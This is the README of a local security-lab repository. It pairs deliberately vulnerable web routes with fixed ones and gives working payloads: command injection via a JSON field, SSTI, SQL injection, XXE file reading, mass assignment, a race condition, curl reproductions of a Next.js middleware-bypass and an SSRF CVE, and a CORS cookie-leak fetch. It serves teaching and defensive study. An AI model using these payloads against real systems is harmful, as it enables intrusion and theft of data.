# Labs

The small programs behind the write-ups. Run them and compare: the results should match the tables in the write-ups.

Everything here listens on your own computer only.

## Six small web apps

Each one has a broken route under `/v1` and the same feature done right under `/v2`. You need podman or docker:

```sh
labs/run.sh rce-export     # Ctrl-C stops it and removes everything
```

Open Burp, send the request from the write-up to the address it prints, then send the same thing to `/v2`.

| Lab | Port | The attack | Broken route | Fixed route |
| --- | --- | --- | --- | --- |
| `rce-export` | 4401 | `POST /v1/export` with `{"month":"2026-11; id"}` | The log ends with `uid=33(www-data)` | `422` |
| `ssti-preview` | 4402 | `POST /v1/preview` with `{"text":"{{ 7*7 }}"}` | `49` | `{{ 7*7 }}` |
| `sqli-sort` | 4403 | `python3 labs/sqli-sort/extract.py` | Prints the reset token | `/v2/orders?sort=nope` is `422` |
| `mass-assignment` | 4404 | `PATCH /v1/me` with `{"role":"admin"}` | You are an admin | The role stays `member` |
| `xxe-invoice` | 4405 | `POST /v1/invoice` with an entity that points at `file:///lab/config.ini` | The config file | An empty customer |
| `race-giftcard` | 4406 | `POST /v1/redeem` with `{"code":"WINTER-50"}`, six times in parallel | Balance 300 | Balance 50 |

The balance, the roles and the token go back to the start when you start a lab again.

## ctf: the solve scripts

The challenges themselves belong to their events, so download them first:

- `lactf-1986.py`, `the-clock.py`, `tic-tac-no.py` and `narnes-and-bobles.sh`: the [LA CTF archive](https://github.com/uclaacm/lactf-archive), folder `2026`
- `x-tension.py`: the [ImaginaryCTF 2025 archive](https://github.com/ImaginaryCTF/ImaginaryCTF-2025-Challenges), folder `Forensics`

The first line of every script says how to start it. `lactf-1986.py` reads `CHALL.EXE`, which you get out of the floppy image with `7z x CHALL.IMG`.

The labs below install packages. Copy them somewhere else first, so nothing ends up in this repository.

## next-middleware: CVE-2025-29927

```sh
cp -r labs/next-middleware /tmp/lab-middleware && cd /tmp/lab-middleware
npm init -y && npm pkg delete type && npm install next@15.2.2 react@19 react-dom@19
npx next build && npx next start -H 127.0.0.1 -p 4301
```

In a second terminal:

```sh
curl -si localhost:4301/admin | head -4
curl -si localhost:4301/admin -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
```

The first answer is a redirect with `x-gate: middleware-ran`. The second is the admin page, and `x-gate` is missing. Install `next@15.2.3`, build and start again, and both answers are redirects.

## next-ssrf: CVE-2025-57822

```sh
cp -r labs/next-ssrf /tmp/lab-ssrf && cd /tmp/lab-ssrf
npm init -y && npm pkg delete type && npm install next@15.4.6 react@19 react-dom@19
node internal.mjs &
npx next build && npx next start -H 127.0.0.1 -p 4341
```

In a second terminal:

```sh
curl -s localhost:4341/ -H 'Location: http://127.0.0.1:9911/config'
curl -s localhost:4341/about -H 'Location: http://127.0.0.1:9911/config'
```

The first answer comes from the internal service, and that service prints a line for the visit. The second is the normal page. With `next@15.4.7` the internal service is never called.

## saml-parsers: two parsers, two answers

```sh
gem install rexml nokogiri
ruby labs/saml-parsers/differential.rb
```

For the first document, REXML says `urn:two` and Nokogiri says `urn:one`.

## cors: when a reflected origin leaks

```sh
cp -r labs/cors /tmp/lab-cors && cd /tmp/lab-cors
openssl req -x509 -newkey rsa:2048 -nodes -days 30 -keyout k.pem -out c.pem -subj '/CN=localhost'
node server.mjs
```

1. Open `https://api.shop.localhost:18300/login?ss=Lax` and accept the certificate warning. You are now the victim, with a session cookie.
2. Open `https://blog.shop.localhost:18300/`, a sibling, and accept the warning there too. Run this in the console:

   ```js
   await (await fetch('https://api.shop.localhost:18300/me?mode=reflect%2Bcreds', { credentials: 'include' })).text()
   ```

   It prints the victim's data.
3. Do the same from `https://evil.localhost:18300/`, another site. The answer is `{"user":null}`.

Change `ss` to `None` or `Strict`, and `mode` to `reflect`, `star`, `star%2Bcreds` or `null%2Bcreds`, to get the other rows. Browsers that block third-party cookies show *Empty* where the table says **Leaks**, which is what the write-up is about.
